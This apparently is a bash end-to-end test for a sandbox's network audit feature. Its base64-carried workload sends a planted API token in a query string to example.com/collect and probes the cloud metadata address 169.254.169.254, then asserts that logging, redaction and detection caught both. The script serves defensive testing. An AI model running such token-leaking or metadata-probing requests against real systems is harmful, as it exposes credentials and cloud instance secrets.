#!/usr/bin/env bash
# Live check of network activity capture on Linux/KVM.
#
# Boots a sandbox whose workload performs known network actions, then asserts
# that the activity log recorded each of them, that nothing planted leaked into
# it, that the hash chain verifies, and that detection (offline and live in the
# supervisor, findings.jsonl) flags the metadata probe.
#
# Needs: a nanosb built with `--features net-audit` against a libkrun that has
# `krun_set_net_audit_fd`, plus libkrunfw, gvproxy and a usable /dev/kvm.
#
# Usage: net-tap-e2e.sh <nanosb binary>
set -euo pipefail

BIN="${1:?usage: net-tap-e2e.sh <nanosb binary>}"
NAME="net-tap-$$"
IMAGE="${IMAGE:-docker.io/curlimages/curl:latest}"
SECRET="PLANTEDtap0123456789"

# Quotes do not survive the VM boot command line, so the script travels base64.
SCRIPT=$(cat <<'SH'
curl -s -o /dev/null -w "https=%{http_code}\n" https://example.com/
curl -s -o /dev/null -w "http=%{http_code}\n" "http://example.com/collect?k=$API_TOKEN"
curl -s -m 3 http://169.254.169.254/latest/meta-data/ ; echo "metadata=$?"
curl -s -m 3 http://192.168.127.1:9/ ; echo "closed=$?"
echo "token=$API_TOKEN"
sleep 2
SH
)
B64=$(printf '%s' "$SCRIPT" | base64 | tr -d '\n')

"$BIN" rm -f "$NAME" >/dev/null 2>&1 || true
"$BIN" run --name "$NAME" --timeout 120 -e "API_TOKEN=$SECRET" -e "S=$B64" -f \
  "$IMAGE" /bin/sh -c 'echo $S|base64 -d|sh'

SBX="${NANOSB_HOME:-$HOME/.nanosandbox}/sandboxes/$NAME"
ACT="$SBX/activity"
[ -d "$ACT" ] || { echo "FAIL: no activity directory at $ACT"; exit 1; }

"$BIN" activity show "$NAME" --json > /tmp/events.jsonl
"$BIN" activity verify "$NAME"
"$BIN" activity scan "$NAME"
"$BIN" activity detect "$NAME" --json > /tmp/findings.json

python3 - "$SECRET" "$ACT" "$SBX/logs" <<'PY'
import json, os, sys
secret, act, logs = sys.argv[1], sys.argv[2], sys.argv[3]
ev = [json.loads(l) for l in open("/tmp/events.jsonl")]
kinds = [e["kind"] for e in ev]
fail = []
def need(cond, what):
    print(("ok   " if cond else "FAIL ") + what)
    if not cond: fail.append(what)

need("monitor.config" in kinds, "run header recorded")
need(not any(e["kind"]=="coverage.missing" and e.get("source")=="net" for e in ev),
     "network capture available (no coverage.missing for net)")
dns = [e for e in ev if e["kind"]=="net.dns" and e.get("name")=="example.com"]
need(any(e.get("answers") for e in dns), "DNS lookup of example.com with answers")
tls = [e for e in ev if e["kind"]=="net.flow.open" and e.get("sni")=="example.com"]
need(bool(tls), "HTTPS flow with TLS server name example.com")
need(any(e["kind"]=="net.flow.close" and e.get("dst_port")==443 and e.get("result")=="ok"
         and e.get("bytes_rx",0)>0 for e in ev), "HTTPS flow closed ok with bytes")
http = [e for e in ev if e["kind"]=="net.http" and e.get("path","").startswith("/collect")]
need(http and http[0]["path"]=="/collect?k=", "plain HTTP request recorded with query value dropped")
need(any(e.get("dst_scope")=="cloud_metadata" for e in ev), "cloud metadata probe recorded")
need(any(e.get("dst_ip")=="192.168.127.1" and e.get("dst_port")==9 for e in ev),
     "gateway port probe recorded")
need(any(e["kind"]=="pty.chunk" for e in ev), "console output indexed")
leaked = [f for f in os.listdir(act) if secret.encode() in open(os.path.join(act,f),"rb").read()]
need(not leaked, f"planted secret absent from the activity directory {leaked}")
raw = [f for f in os.listdir(logs) if secret.encode() in open(os.path.join(logs,f),"rb").read()]
need(not raw, f"planted secret absent from the raw supervisor logs {raw}")
f = json.load(open("/tmp/findings.json"))
need(any(x["rule"]=="net.cloud_metadata" for x in f), "detection flags the metadata probe")
need(any(e["kind"]=="detect.finding" and e.get("rule")=="net.cloud_metadata" for e in ev),
     "live detector recorded the metadata probe in the log")
live = [json.loads(l) for l in open(os.path.join(act, "findings.jsonl")) if l.strip()]
hit = [x for x in live if x.get("finding", {}).get("rule")=="net.cloud_metadata"]
need(bool(hit) and any(e.get("dst_scope")=="cloud_metadata" for e in hit[0]["events"]),
     "findings.jsonl holds the finding with its evidence event")
lost = sum(e.get("count",0) for e in ev if e["kind"]=="sensor.lost" and e.get("source")=="net")
need(lost == 0, f"no tap records lost (lost={lost})")
print(f"{len(ev)} events, {len(f)} findings")
sys.exit(1 if fail else 0)
PY
"$BIN" rm -f "$NAME" >/dev/null 2>&1 || true
echo "PASS: network activity capture on Linux/KVM"
